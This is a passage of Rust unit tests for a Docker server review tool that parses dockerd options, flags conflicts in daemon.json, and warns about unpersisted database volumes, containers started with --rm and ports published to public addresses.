        let odd = "# /etc/systemd/system/docker.service\n[Service]\nEnvironment=SIZE=7m\n\
                   ExecStart=-/usr/bin/dockerd -D -Hfd:// -H=tcp://127.0.0.1:2375 --log-opt \"max-size=${SIZE}\" -g /srv/docker\n";
        let d = unit(odd, &[]);
        let all: Vec<(&str, &str)> = d.next.iter().map(|f| (f.key.as_str(), f.value.as_str())).collect();
        assert_eq!(
            all,
            vec![
                ("debug", ""),
                ("hosts", "fd://"),
                ("hosts", "tcp://127.0.0.1:2375"),
                ("log-opts", "max-size=7m"),
                ("data-root", "/srv/docker")
            ]
        );
        assert!(unit("", &[]).next.is_empty(), "no unit at all");
    }

    #[test]
    fn test_options_of_the_running_dockerd() {
        let running = split_words("/usr/bin/dockerd -H fd:// --log-opt max-size=5m");
        // the unit was changed since: the next start decides, but systemd may still have the old one loaded
        let read = |_: &str| None;
        let d = dockerd_of(&unit_command(UNIT_CE, &read), &running, Some(7));
        assert!(!d.next.iter().any(|f| f.key == "log-opts") && d.only_running.len() == 1);
        assert_eq!(d.sets("log-opts").map(|f| f.from.as_str()), Some("the command line of the running dockerd"));
        assert_eq!(d.args.len(), 3, "a check of daemon.json goes by the next start");
        // the unit starts a script, or there is no unit: what runs is all there is
        for cat in ["# /etc/systemd/system/docker.service\n[Service]\nExecStart=/usr/local/bin/start-docker.sh --log-opt\n", ""] {
            let d = dockerd_of(&unit_command(cat, &read), &running, Some(7));
            assert!(d.known && d.only_running.is_empty() && d.next.iter().any(|f| f.key == "log-opts"), "{:?}", d);
            assert_eq!(d.args, vec!["-H", "fd://", "--log-opt", "max-size=5m"]);
        }
        // Docker stopped: a script keeps its options to itself, a unit with dockerd in it doesn't
        let script = "# /etc/systemd/system/docker.service\n[Service]\nExecStart=/usr/local/bin/start-docker.sh\n";
        assert!(!unit(script, &[]).known && !unit("", &[]).known && unit(UNIT_CE, &[]).known);
    }

    #[test]
    fn test_another_dockerd_next_to_the_system() {
        let usual = |line: &str| on_the_usual_socket(&split_words(line));
        assert!(usual("/usr/bin/dockerd -H fd:// --containerd=/run/containerd/containerd.sock") && usual("dockerd"));
        assert!(usual("dockerd -H unix:///var/run/docker.sock -H tcp://0.0.0.0:2375") && usual("dockerd --host=tcp://127.0.0.1:2375"));
        // its daemon.json is none of our business
        assert!(!usual("dockerd -H unix:///run/ci/docker.sock --config-file=/etc/docker-ci.json --data-root /srv/ci"));
    }

    #[test]
    fn test_effective_settings() {
        let d = started(&format!(
            "dockerd -H fd:// -H tcp://0.0.0.0:2375 --log-opt max-size=5m --log-opt max-file=2 --tlsverify --iptables=false --icc=true \
             --default-network-opt=bridge={}=127.0.0.1",
            NET_BIND_OPT
        ));
        let doc = json!({"live-restore": true, "log-driver": "local"});
        let all = effective(Some(&doc), &d.next).unwrap();
        assert_eq!(all["live-restore"], json!(true), "what only the file has stays");
        let limits = LogConfig { driver: "local".into(), max_size: Some("5m".into()), max_file: Some("2".into()), compress: true };
        assert_eq!(log_config(Some(&all)), limits);
        assert_eq!(all["hosts"], json!(["fd://", "tcp://0.0.0.0:2375"]));
        assert_eq!((&all["tlsverify"], &all["iptables"], &all["icc"]), (&json!(true), &json!(false), &json!(true)));
        assert_eq!(bind_defaults(Some(&all)), BindDefaults { bridge: false, networks: true });
        assert_eq!((effective(Some(&doc), &[]), effective(None, &[])), (Some(doc), None));

        // the log limit of the command line is a limit: nothing to warn about, and it is shown with its place
        let mut s = state(None, Some(vec![]));
        s.dockerd = unit(UNIT_DEBIAN, &[(DEFAULT_FILE, "DOCKER_OPTS='--log-opt max-size=5m'\n")]);
        let f = review(&s);
        assert!(f[0].level == sys::Level::Ok && f[0].message == "log-opts max-size=5m max-file=1", "{:?}", f);
        let show = plain(&render_show(&s));
        assert!(show.contains("--log-opt max-size=5m (/etc/default/docker)") && !show.contains("containerd"), "{}", show);
        // options there without a limit: daemon.json can't add one, so `update` is no fix
        s.dockerd = unit(UNIT_DEBIAN, &[(DEFAULT_FILE, "DOCKER_OPTS='--log-opt labels=app'\n")]);
        let f = review(&s);
        assert!(f[0].key == "no-log-limit" && f[0].fix.is_none() && details(&f[0]).contains("add --log-opt max-size=10m where"), "{:?}", f);
        // the same for a default bind that covers docker run only: `update --bind local` would be refused
        s.dockerd = unit(UNIT_DEBIAN, &[(DEFAULT_FILE, "DOCKER_OPTS='--ip 127.0.0.1'\n")]);
        s.version = Some((29, 10));
        let half = |s: &DockerState| review(s).into_iter().find(|x| x.key == "bind-docker-run-only").expect("half");
        let f = half(&s);
        assert!(f.fix.is_none() && f.message.contains("127.0.0.1 (--ip 127.0.0.1 in /etc/default/docker) covers"), "{:?}", f);
        assert!(details(&f).contains("host_binding_ipv4=127.0.0.1 where --ip 127.0.0.1 in /etc/default/docker is"), "{:?}", f.details);
        (s.dockerd, s.daemon_json) = (unit(UNIT_DEBIAN, &[]), Some(json!({"ip": "127.0.0.1"})));
        assert_eq!(half(&s).fix.as_deref(), Some(FIX_BIND));
    }

    #[test]
    fn test_never_write_what_the_command_line_sets() {
        let limits = Some(("10M", "3"));
        let opts = |line: &str| unit(UNIT_DEBIAN, &[(DEFAULT_FILE, &format!("DOCKER_OPTS=\"{}\"\n", line))]);

        // the case of the report: --log-opt in the unit, and sq wrote log-opts into the file; Docker didn't start again
        let d = opts("--log-opt max-size=5m");
        assert_eq!(new_config(None, &d, limits, None, true), Ok((json!({}), vec![])));
        assert_eq!(new_config(None, &d, limits, Some("local"), false), Ok((json!({"ip": "127.0.0.1"}), vec![])));
        // the same for the default bind, each half for itself
        let d = opts("--ip 127.0.0.1");
        let (doc, _) = new_config(None, &d, limits, Some("local"), true).unwrap();
        assert_eq!(doc, json!({"log-opts": {"max-size": "10m", "max-file": "3"}}), "no \"ip\", and no half of it either");
        let d = opts("--default-network-opt=bridge=com.docker.network.driver.mtu=1400");
        let (doc, _) = new_config(None, &d, None, Some("local"), true).unwrap();
        assert_eq!(doc, json!({"ip": "127.0.0.1"}));

        // both already there: Docker would not start, so sq's own keys go out of the file
        let d = opts("--log-opt max-size=5m");
        let broken = json!({"log-opts": {"max-size": "10m"}, "live-restore": true});
        let (doc, out) = new_config(Some(&broken), &d, limits, None, true).unwrap();
        assert_eq!(doc, json!({"live-restore": true}));
        assert_eq!(out.iter().map(|f| f.key.as_str()).collect::<Vec<_>>(), vec!["log-opts"]);
        // any other setting in both places is the admin's to sort out, before sq writes anything
        let d = opts("--log-driver=json-file");
        let e = new_config(Some(&json!({"log-driver": "journald"})), &d, limits, None, true).unwrap_err();
        assert!(e.contains("\"log-driver\"") && e.contains("--log-driver json-file in /etc/default/docker"), "{}", e);
        assert!(new_config(Some(&json!([1])), &d, limits, None, true).is_err());

        // `runtimes` is the one thing Docker takes from both
        let d = opts("--add-runtime=nvidia=/usr/bin/nvidia-container-runtime --log-opt max-file=2");
        let doc = json!({"runtimes": {"x": {}}, "log-opts": {}, "ip": "127.0.0.1"});
        assert_eq!(conflicts(Some(&doc), &d.next).iter().map(|f| f.key.as_str()).collect::<Vec<_>>(), vec!["log-opts"]);
        assert!(conflicts(None, &d.next).is_empty() && conflicts(Some(&doc), &[]).is_empty());

        // the review finds it before the next reboot does
        let mut s = state(Some(broken), Some(vec![]));
        s.dockerd = opts("--log-opt max-size=5m");
        let f = review(&s);
        assert_eq!((f[0].level, f[0].key.as_str(), f[0].fix.as_deref()), (sys::Level::Fail, "config-conflict:log-opts", Some(FIX_UPDATE)));
        assert!(f[0].message.contains("--log-opt max-size=5m in /etc/default/docker: Docker does not start with both"), "{}", f[0].message);
        assert!(render_show(&s).contains("(Docker does not start with it"));
        // the file is newer than the daemon, but nothing may talk someone into the restart that takes Docker down
        s.pending_restart = true;
        assert!(!review(&s).iter().any(|x| x.message.contains("not in effect yet")), "{:?}", review(&s));
        s.dockerd = opts("--live-restore");
        let f = review(&s);
        assert_eq!((f[0].key.as_str(), f[0].fix.as_deref()), ("config-conflict:live-restore", None), "not a key sq writes");
    }

    #[test]
    fn test_dockerd_validate() {
        // Docker 23 to 29, as printed
        assert_eq!(parse_validate("configuration OK\n"), Verdict::Valid);
        let rejected = |out: &str| match parse_validate(out) {
            Verdict::Rejected(why) => why,
            other => panic!("{:?}", other),
        };
        let unknown_key = "unable to configure the Docker daemon with file /etc/docker/daemon.json: the following directives don't match any \
                           configuration option: nosuch\n";
        assert_eq!(rejected(unknown_key), "the following directives don't match any configuration option: nosuch");
        let both = "unable to configure the Docker daemon with file /t: the following directives are specified both as a flag and in the \
                    configuration file: log-opts: (from flag: map[max-file:3], from file: map[max-size:10m])";
        assert!(rejected(both).starts_with("the following directives are specified both as a flag"));
        // Docker 20.10 has no such option; nothing printed; no dockerd here; no rights: no verdict about the file
        for out in [
            "unknown flag: --validate\nSee 'dockerd --help'.\n",
            "",
            "sh: 1: dockerd: not found\n",
            "unable to configure the Docker daemon with file /etc/docker/daemon.json: open /etc/docker/daemon.json: permission denied\n",
            "invalid userland-proxy-path: userland-proxy is enabled, but userland-proxy-path is not set\n",
        ] {
            assert_eq!(parse_validate(out), Verdict::Unknown, "{}", out);
        }

        // the options of the unit go along, except the file it names itself
        let args: Vec<String> =
            ["-H", "fd://", "--config-file", "/a.json", "--log-opt", "max-size=5m", "--config-file=/b.json"].map(String::from).into();
        assert_eq!(validate_cmd("\"$t\"", &args), "dockerd --validate --config-file \"$t\" '-H' 'fd://' '--log-opt' 'max-size=5m'");

        let mut s = state(Some(json!({"nosuch": 1, "log-opts": {"max-size": "10m"}})), Some(vec![]));
        s.verdict = parse_validate(unknown_key);
        let f = review(&s);
        assert_eq!((f[0].level, f[0].key.as_str()), (sys::Level::Fail, "daemon-json-rejected"));
        assert!(f[0].message.ends_with("configuration option: nosuch") && f[0].message.contains("until the next restart or reboot"));
    }

    // ---- A5: -y leaves the address settings alone -----------------------------------------------------------------

    #[test]
    fn test_yes_keeps_the_default_bind() {
        let args = |list: &[&str]| {
            let list: Vec<String> = list.iter().map(|a| a.to_string()).collect();
            sys::parse_or_exit(CMD, &list, &["--max-size", "--max-file", "--bind", "--restart"], &[])
        };
        assert!(keeps_bind(&args(&["-y"])) && keeps_bind(&args(&["-y", "--max-size", "20M"])));
        assert!(!keeps_bind(&args(&["-y", "--bind", "all"])), "asked for by name");
        assert!(!keeps_bind(&args(&[])), "the question is asked");

        // without an answer both address settings stay: "ip" was missing here, and -y answered "all", which deleted the other
        let doc = json!({"default-network-opts": {"bridge": {NET_BIND_OPT: "127.0.0.1"}}});
        let (new, _) = new_config(Some(&doc), &Dockerd::default(), Some(("10M", "3")), None, true).unwrap();
        assert_eq!(new["default-network-opts"], doc["default-network-opts"]);
        assert_eq!(bind_defaults(Some(&new)), BindDefaults { bridge: false, networks: true });
        let (new, _) = new_config(Some(&doc), &Dockerd::default(), None, Some("all"), true).unwrap();
        assert_eq!(new, json!({}), "an answer is an answer");
    }

    // ---- D3: emptying the log of a running container --------------------------------------------------------------

    #[test]
    fn test_clean_leaves_rotated_logs_alone() {
        let c = |name: &str, running: bool, max: Option<&str>, bytes: u64| Container {
            name: name.into(),
            running,
            path: format!("/x/{}.log", name),
            max_size: max.map(String::from),
            bytes: Some(bytes),
            ..Default::default()
        };
        let list = [
            c("web", true, None, 300),
            c("small", true, None, 50),
            c("rotated", true, Some("500m"), 400),
            c("old", false, Some("500m"), 400),
            Container { bytes: None, ..c("unknown", true, None, 0) },
            Container { path: String::new(), ..c("journald", true, None, 900) },
        ];
        let names = |l: &[&Container]| l.iter().map(|c| c.name.clone()).collect::<Vec<_>>();
        let (targets, limited) = clean_targets(&list, 100);
        assert_eq!(names(&targets), vec!["web", "old"], "a stopped container opens its log anew");
        assert_eq!(names(&limited), vec!["rotated"], "Docker writes on at the old place: a hole of zero bytes breaks docker logs");

        // which daemons remember the old size
        let on = |version| DockerState { version, ..Default::default() }.log_hangs();
        assert!(!on(Some((20, 10))) && on(Some((23, 0))) && on(Some((29, 10))) && on(None), "not known: assume it");
    }

    #[test]
    fn test_restart_order_after_clean() {
        let c = |name: &str, network: &str| Container {
            id: format!("id-{}", name),
            name: name.into(),
            running: true,
            status: "running".into(),
            network: network.into(),
            ..Default::default()
        };
        // torrent uses the network of vpn and is listed first; probe hangs on torrent's network
        let list = vec![
            c("probe", "container:torrent"),
            c("torrent", "container:id-vpn"),
            c("vpn", "bridge"),
            c("web", "app_default"),
            Container { status: "paused".into(), ..c("asleep", "bridge") },
            Container { service: "api".into(), ..c("api.1.x", "bridge") },
            Container { pod: true, ..c("k8s_app", "container:id-pause") },
            Container { running: false, status: "exited".into(), ..c("old", "container:id-vpn") },
        ];
        let order = |emptied: &[&str]| {
            let emptied: Vec<&Container> = list.iter().filter(|c| emptied.contains(&c.name.as_str())).collect();
            restart_order(&list, &emptied).iter().map(|c| c.name.clone()).collect::<Vec<_>>()
        };
        assert_eq!(order(&["web"]), vec!["web"]);
        assert_eq!(order(&["vpn"]), vec!["vpn", "torrent", "probe"], "they lose their network when its owner restarts");
        assert_eq!(order(&["torrent", "vpn"]), vec!["vpn", "torrent", "probe"], "the owner of the network first");
        assert!(order(&["asleep", "api.1.x", "k8s_app"]).is_empty(), "paused, Swarm and Kubernetes are left to you");
        assert!(order(&[]).is_empty());

        let list = vec![Container { health: "unhealthy".into(), ..c("web", "bridge") }, c("side", "container:id-web")];
        let all: Vec<&Container> = list.iter().collect();
        assert_eq!(describe_restart(&all, &list), "web (unhealthy now), side (uses the network of web)");
    }

    // ---- D4, section 5 item 7: data -------------------------------------------------------------------------------

    /// `docker container inspect` (Docker 29, shortened) of a `docker run` and of a compose container, both from an image
    /// with `VOLUME`, and of one that uses an old volume by its hex name.
    const VOLUMES: &str = r#"[
      {"Name":"/x1","Path":"docker-entrypoint.sh","Args":["postgres"],"State":{"Running":true},"HostConfig":{"Binds":null,"AutoRemove":false},
       "Mounts":[{"Type":"volume","Name":"364544aa6a949565487ea172a4c0eed8576f2ed6c19021fae379cf6c88b9a607","Source":"/var/lib/docker/volumes/364544aa6a949565487ea172a4c0eed8576f2ed6c19021fae379cf6c88b9a607/_data","Destination":"/var/lib/postgresql/data","RW":true}],
       "Config":{"Image":"postgres:16","User":"","Env":["POSTGRES_PASSWORD=x","PGDATA=/var/lib/postgresql/data"],"Labels":{}}},
      {"Name":"/shop-db-1","Path":"docker-entrypoint.sh","Args":["mysqld"],"State":{"Running":true},
       "HostConfig":{"Binds":null,"Mounts":[{"Type":"volume","Source":"2c71edcd5390dbf235d26050bf504c3c7adfd5656b18e46eb72c6a6b299196a7","Target":"/var/lib/mysql"}]},
       "Mounts":[{"Type":"volume","Name":"2c71edcd5390dbf235d26050bf504c3c7adfd5656b18e46eb72c6a6b299196a7","Source":"/v","Destination":"/var/lib/mysql","RW":true}],
       "Config":{"Image":"mysql:8","Labels":{"com.docker.compose.project.config_files":"/srv/shop/compose.yml","com.docker.compose.project.working_dir":"/srv/shop","com.docker.compose.service":"db"}}},
      {"Name":"/kept","State":{"Running":true},
       "HostConfig":{"Binds":["364544aa6a949565487ea172a4c0eed8576f2ed6c19021fae379cf6c88b9a607:/var/lib/postgresql/data:rw"]},
       "Mounts":[{"Type":"volume","Name":"364544aa6a949565487ea172a4c0eed8576f2ed6c19021fae379cf6c88b9a607","Source":"/v","Destination":"/var/lib/postgresql/data","RW":true}],
       "Config":{"Image":"postgres:16"}},
      {"Name":"/named","State":{"Running":true},"HostConfig":{"Binds":["pg:/var/lib/postgresql/data"],"AutoRemove":true},
       "Mounts":[{"Type":"volume","Name":"pg","Source":"/v","Destination":"/var/lib/postgresql/data","RW":true}],"Config":{"Image":"postgres:16"}}
    ]"#;

    #[test]
    fn test_volumes_without_a_name() {
        let list = parse_inspect(VOLUMES);
        let unnamed = list.iter().map(|c| (c.name.as_str(), c.unnamed_volumes().len())).collect::<Vec<_>>();
        // compose hands the volume of the old container over in HostConfig.Mounts: still without a name in its file
        assert_eq!(unnamed, vec![("x1", 1), ("shop-db-1", 1), ("kept", 0), ("named", 0)]);
        assert_eq!(
            (list[0].pgdata.as_str(), list[0].command.join(" ")),
            ("/var/lib/postgresql/data", "docker-entrypoint.sh postgres".into())
        );
        assert!(list[3].auto_remove && !list[0].auto_remove && list[1].project_dir == "/srv/shop");

        // what creating them again does: only what goes beyond "named volumes stay"
        let notes = |c: &Container, down: bool| data_notes(&[c], down).iter().map(|l| plain(l)).collect::<Vec<_>>().join("\n");
        let run = notes(&list[0], false);
        assert!(run.contains("a new docker run starts with an empty one") && run.contains("docker run --volumes-from x1-old"), "{}", run);
        assert!(run.contains("docker rm x1-old once the new one works"), "with restart policy always the old one would come back: {}", run);
        assert_eq!(notes(&list[1], false), "", "docker compose up hands the volume to the new container");
        let down = notes(&list[1], true);
        assert!(down.contains("docker compose down leaves it behind") && down.contains("name: 2c71edcd"), "{}", down);
        assert!(notes(&list[2], true).is_empty(), "a volume given by its name stays");
        assert!(notes(&list[3], false).contains("--rm: when it stops, Docker deletes it with every file written inside"));
        let temp = Container { auto_remove: true, ..list[0].clone() };
        assert!(notes(&temp, false).contains("Docker deletes its data in /var/lib/postgresql/data too"));
        let task = Container { service: "db".into(), ..list[0].clone() };
        assert!(notes(&task, false).is_empty(), "Swarm creates its containers itself");

        // the advice to create a container again carries it: here for a port that should be private
        let mut db = list[0].clone();
        db.ports = vec![port("0.0.0.0", 5432, 5432), port("0.0.0.0", 9000, 9000)];
        let f = exposure_findings(&[db], None, BindDefaults::default());
        assert_eq!(f.iter().filter(|x| details(x).contains("--volumes-from x1-old")).count(), 1, "once per container: {:?}", f);
        assert!(f.iter().filter(|x| x.is_open()).all(|x| details(x).contains("files written inside the container are lost")));
    }

    #[test]
    fn test_data_of_databases() {
        let list = parse_inspect(VOLUMES);
        let f = review(&state(Some(json!({"log-driver": "journald"})), Some(list.clone())));
        let of = |name: &str| f.iter().find(|x| x.key == format!("unnamed-data:{}", name));
        let run = of("x1").expect("docker run");
        assert_eq!(run.level, sys::Level::Warn);
        assert!(run.message.contains("container x1 (postgres:16) keeps its data in a volume without a name"), "{}", run.message);
        assert!(details(run).contains("-v 364544aa6a949565487ea172a4c0eed8576f2ed6c19021fae379cf6c88b9a607:/var/lib/postgresql/data"));
        let compose = of("shop-db-1").expect("compose");
        assert!(compose.message.contains("docker compose up -d takes it over, but docker compose down and up starts with an empty one"));
        let d = details(compose);
        assert!(d.contains("/srv/shop/compose.yml, service db") && d.contains("- db_data:/var/lib/mysql"), "{}", d);
        assert!(d.contains("db_data: {external: true, name: 2c71edcd5390dbf235d26050bf504c3c7adfd5656b18e46eb72c6a6b299196a7}"), "{}", d);
        assert!(of("kept").is_none() && of("named").is_none());

        // no volume at all, and what is no problem: a folder of the server, memory on purpose, a client, another image
        let c = |image: &str, mounts: Vec<Mount>| Container {
            name: "db".into(),
            running: true,
            image: image.into(),
            mounts,
            ..Default::default()
        };
        let at = |kind: &str, target: &str| Mount { kind: kind.into(), target: target.into(), rw: true, ..Default::default() };
        let inside = |dir: &str| Some(DataPlace::Inside(dir.to_string()));
        assert_eq!(data_at_risk(&c("ghcr.io/x/postgis:16-3.4", vec![at("bind", "/etc/postgresql")])), inside("/var/lib/postgresql/data"));
        assert_eq!(data_at_risk(&c("docker.io/library/mongo@sha256:aa", vec![])), inside("/data/db"));
        assert_eq!(data_at_risk(&c("bitnami/postgresql:16", vec![])), inside("/bitnami/postgresql"));
        assert_eq!(data_at_risk(&c("mcr.microsoft.com/mssql/server:2022-latest", vec![])), inside("/var/opt/mssql"));
        assert_eq!(data_at_risk(&c("postgres:16", vec![at("bind", "/var/lib/postgresql")])), None, "a folder above it");
        assert_eq!(data_at_risk(&c("postgres:16", vec![at("tmpfs", "/var/lib/postgresql/data")])), None);
        // `docker run --tmpfs /var/lib/clickhouse`: Docker lists it in HostConfig only
        let test_db = r#"[{"Name":"/ch","Config":{"Image":"clickhouse/clickhouse-server:26.7.3"},"Path":"/entrypoint.sh","Args":[],"Mounts":[],
          "HostConfig":{"Tmpfs":{"/var/lib/clickhouse":""}}}]"#;
        let test_db = &parse_inspect(test_db)[0];
        assert_eq!((test_db.mounts.len(), test_db.mounts[0].kind.as_str(), data_at_risk(test_db)), (1, "tmpfs", None));
        assert_eq!(data_at_risk(&c("redis:7", vec![])), None, "a cache fills itself again");
        assert_eq!(data_at_risk(&c("prodrigestivill/postgres-backup-local:16", vec![])), None);
        let backup = Container { command: vec!["/bin/sh".into(), "-c".into()], ..c("postgres:16", vec![]) };
        assert_eq!(data_at_risk(&backup), None, "a backup job with the database's image");
        // PostgreSQL 18 moved its folder: the image says where
        let moved =
            Container { pgdata: "/var/lib/postgresql/18/docker".into(), ..c("postgres:18", vec![at("volume", "/var/lib/postgresql")]) };
        assert_eq!(data_at_risk(&moved), None);

        let web = Container { mounts: vec![Mount { unnamed: true, ..at("volume", "/cache") }], ..c("nginx:1", vec![]) };
        let f = review(&state(Some(json!({"log-driver": "journald"})), Some(vec![web])));
        let note = f.iter().find(|x| x.message.starts_with("volumes without a name: db /cache")).expect("note");
        assert_eq!(note.level, sys::Level::Info, "not a database: good to know");
    }

    // ---- A9: --rm -------------------------------------------------------------------------------------------------

    #[test]
    fn test_containers_started_with_rm() {
        let now = 1_800_000_000;
        let c = |name: &str, age: i64| Container {
            name: name.into(),
            running: true,
            restart: "no".into(),
            auto_remove: true,
            started: Some(now - age),
            ..Default::default()
        };
        let mut s = state(Some(json!({"log-driver": "journald"})), Some(vec![c("proxy", 90 * DAY), c("build", 3_600), c("vpn", 9 * DAY)]));
        s.now = now;
        s.started_by = vec![("vpn".into(), "/etc/systemd/system/vpn.service".into())];
        let f = review(&s);
        let gone = f.iter().find(|x| x.key == "gone-after-reboot:proxy").expect("gone");
        assert_eq!((gone.level, gone.fix.as_deref()), (sys::Level::Warn, None));
        assert!(details(gone).contains("docker update refuses it for --rm") && details(gone).contains("let a systemd unit start it"));
        assert!(!f.iter().any(|x| x.fix.as_deref().is_some_and(|x| x.contains("update --restart"))), "Docker refuses that: {:?}", f);
        assert_eq!(f.iter().filter(|x| x.is_open()).count(), 1, "{:?}", f);
        assert!(f.iter().any(|x| x.message == "started with --rm less than a day ago, gone after a reboot: build"));
        assert!(f.iter().any(|x| x.message == "no restart policy, started by something else: vpn (/etc/systemd/system/vpn.service)"));

        // a database: the data goes with it, in one finding
        let volume =
            Mount { kind: "volume".into(), name: "a".repeat(64), target: "/var/lib/mysql".into(), unnamed: true, ..Default::default() };
        for mounts in [vec![volume], vec![]] {
            s.containers = Some(vec![Container { image: "mysql:8".into(), mounts, ..c("db", 9 * DAY) }]);
            let f = review(&s);
            assert_eq!(f.iter().filter(|x| x.is_open()).map(|x| x.key.as_str()).collect::<Vec<_>>(), vec!["unnamed-data:db"]);
            let lost = f.iter().find(|x| x.is_open()).expect("lost");
            assert!(lost.message.ends_with("when it stops, also at a reboot, Docker deletes it and its data in /var/lib/mysql"));
            assert!(details(lost).contains("copy the data out first: docker cp db:/var/lib/mysql <folder>"), "{:?}", lost.details);
        }

        // Swarm, Kubernetes and a terminal have their own way: no policy is no finding there
        let mut managed: Vec<Container> = ["a", "b", "c"].map(|n| Container { auto_remove: false, ..c(n, 9 * DAY) }).into();
        (managed[0].service, managed[1].pod, managed[2].one_off) = ("api".into(), true, true);
        s.containers = Some(managed);
        assert!(!review(&s).iter().any(|x| x.is_open()), "{:?}", review(&s));
        // so have the tunnels sq runs itself
        s.containers = Some(vec![c("sq-tunnel-db", 9 * DAY)]);
        assert!(!review(&s).iter().any(|x| x.is_open()), "{:?}", review(&s));
    }

    #[test]
    fn test_started_by_a_unit_or_cron() {
        let files: Vec<(String, String)> = [
            ("/etc/systemd/system/vpn.service", "[Service]\nExecStart=/usr/bin/docker run --rm --name vpn -p 51820:51820/udp acme/wg\n"),
            ("/etc/systemd/system/shop.service", "[Service]\nWorkingDirectory=/srv/shop\nExecStart=/usr/bin/docker compose up\n"),
            ("/etc/cron.d/jobs", "# docker start old\n@reboot root docker start cache\n"),
        ]
        .map(|(p, t)| (p.to_string(), t.to_string()))
        .into();
        let c = |name: &str, dir: &str| Container { name: name.into(), project_dir: dir.into(), ..Default::default() };
        assert_eq!(started_by(&c("vpn", ""), &files), Some("/etc/systemd/system/vpn.service"));
        assert_eq!(started_by(&c("shop-db-1", "/srv/shop"), &files), Some("/etc/systemd/system/shop.service"));
        assert_eq!(started_by(&c("cache", ""), &files), Some("/etc/cron.d/jobs"));
        assert_eq!(started_by(&c("old", ""), &files), None, "a comment starts nothing");
        assert_eq!(started_by(&c("vp", ""), &files), None, "a whole word");
        assert_eq!(started_by(&c("web", "/srv/web"), &files), None);
    }

    // ---- F6: every way to the internet ----------------------------------------------------------------------------

    #[test]
    fn test_ports_on_an_address_of_the_server() {
        let addrs = "1: lo    inet 127.0.0.1/8 scope host lo\n2: ens4    inet 10.148.0.5/32 metric 100 scope global dynamic ens4\\ valid_lft 1\n\
                     2: ens4    inet6 fe80::1/64 scope link \n3: tailscale0    inet 100.101.5.9/32 scope global tailscale0\n\
                     4: docker0    inet 172.17.0.1/16 brd 172.17.255.255 scope global docker0\n5: br-0a1b2c3d4e5f    inet 172.18.0.1/16 scope global br-0a1b2c3d4e5f\n\
                     6: wg0    inet 10.8.0.1/24 scope global wg0\n7: ens5    inet 192.168.7.2/24 scope global ens5\n";
        let routes = "default via 10.148.0.1 dev ens4 proto dhcp src 10.148.0.5 metric 100\n";
        let at = |ip: &str, cloud| network_of(ip, addrs, routes, cloud);
        assert_eq!(at("10.148.0.5", Some("Google Cloud")), Network::Cloud("Google Cloud"));
        assert_eq!(at("10.148.0.5", None), Network::Lan);
        assert_eq!((at("100.101.5.9", Some("AWS")), at("10.8.0.1", Some("AWS"))), (Network::Vpn, Network::Vpn));
        assert_eq!((at("172.17.0.1", Some("AWS")), at("172.18.0.1", Some("AWS"))), (Network::Docker, Network::Docker));
        assert_eq!(at("192.168.7.2", Some("AWS")), Network::Lan, "not the interface to the internet");
        // a server that has its public address itself is not behind such a translation
        let public = format!("{}8: ens4    inet 203.0.113.5/24 scope global ens4\n", addrs);
        assert_eq!(network_of("10.148.0.5", &public, routes, Some("Hetzner")), Network::Lan);
        assert_eq!(network_of("10.9.9.9", "", "", Some("AWS")), Network::Lan, "an address that is gone");

        assert_eq!(cloud_name("Google", "Google Compute Engine", "", ""), Some("Google Cloud"));
        assert_eq!(cloud_name("Amazon EC2", "t3.micro", "", "i-0ab"), Some("AWS"));
        assert_eq!(cloud_name("Xen", "HVM domU", "4.11.amazon", ""), Some("AWS"));
        assert_eq!(cloud_name("Microsoft Corporation", "Virtual Machine", "7.0", "7783-7084-3265-9085-8269-3286-77"), Some("Azure"));
        assert_eq!(cloud_name("Microsoft Corporation", "Virtual Machine", "7.0", ""), None, "Hyper-V at home");
        assert_eq!(
            (cloud_name("QEMU", "Standard PC", "", "OracleCloud.com"), cloud_name("Hetzner", "vServer", "", "")),
            (Some("Oracle Cloud"), None)
        );

        let c = |name: &str, ip: &str, p: u16, network: Network| Container {
            name: name.into(),
            running: true,
            ports: vec![port(ip, p, p)],
            networks: vec![(ip.into(), network)],
            ..Default::default()
        };
        let list = [
            c("api", "203.0.113.5", 9000, Network::Lan),
            c("db", "203.0.113.5", 5432, Network::Lan),
            c("cloud", "10.148.0.5", 5432, Network::Cloud("Google Cloud")),
            c("lan", "192.168.7.2", 6379, Network::Lan),
            c("vpn", "100.101.5.9", 8080, Network::Vpn),
            c("bridge", "172.17.0.1", 8081, Network::Docker),
        ];
        let f = exposure_findings(&list, None, BindDefaults::default());
        let of =
            |key: &str| f.iter().find(|x| x.key == format!("public-port:{}/tcp", key)).unwrap_or_else(|| panic!("{} in {:#?}", key, f));
        assert_eq!(of("api:9000").level, sys::Level::Warn);
        assert_eq!(
            of("api:9000").message,
            "container api publishes 9000/tcp on 203.0.113.5 to everyone (Docker's ports aren't filtered by ufw)"
        );
        assert_eq!(of("db:5432").level, sys::Level::Fail, "a database on the public address");
        let cloud = of("cloud:5432");
        assert_eq!(cloud.level, sys::Level::Warn, "whether an address is mapped can't be seen from here");
        assert!(cloud.message.contains("to the internet if Google Cloud maps a public address to this server"), "{}", cloud.message);
        assert_eq!(f.iter().filter(|x| x.is_open()).count(), 3);
        let private = f.iter().find(|x| x.message.starts_with("published on a private address")).expect("private");
        assert_eq!(private.level, sys::Level::Info);
        assert_eq!(
            private.message,
            "published on a private address, reachable from that network only: lan 6379 on 192.168.7.2 (local network), \
             vpn 8080 on 100.101.5.9 (VPN), bridge 8081 on 172.17.0.1 (Docker's own network)"
        );
        assert!(!f.iter().any(|x| x.level == sys::Level::Ok));
        let f = exposure_findings(&list[3..], None, BindDefaults::default());
        assert!(f.iter().any(|x| x.level == sys::Level::Ok) && !f.iter().any(|x| x.is_open()));
        let f = exposure_findings(&list[2..3], None, BindDefaults::default());
        assert!(!f.iter().any(|x| x.level == sys::Level::Ok), "not in one breath with the warning: {:?}", f);
    }

    /// `docker service inspect` (Docker 29, shortened).
    const SERVICES: &str = r#"[
      {"ID":"a","Spec":{"Name":"shop_api","Labels":{},"TaskTemplate":{"ContainerSpec":{"Image":"acme/api:1","Labels":{}}}},
       "Endpoint":{"Ports":[{"Protocol":"tcp","TargetPort":80,"PublishedPort":8080,"PublishMode":"ingress"},
                            {"Protocol":"tcp","TargetPort":9000,"PublishedPort":9000,"PublishMode":"host"}]}},
      {"ID":"b","Spec":{"Name":"shop_db","TaskTemplate":{"ContainerSpec":{"Labels":{"sq-firewall-exception":"5432"}}}},
       "Endpoint":{"Ports":[{"Protocol":"tcp","TargetPort":5432,"PublishedPort":5432,"PublishMode":"ingress"}]}},
      {"ID":"c","Spec":{"Name":"shop_worker"},"Endpoint":{}}
    ]"#;

    #[test]
    fn test_swarm_ports() {
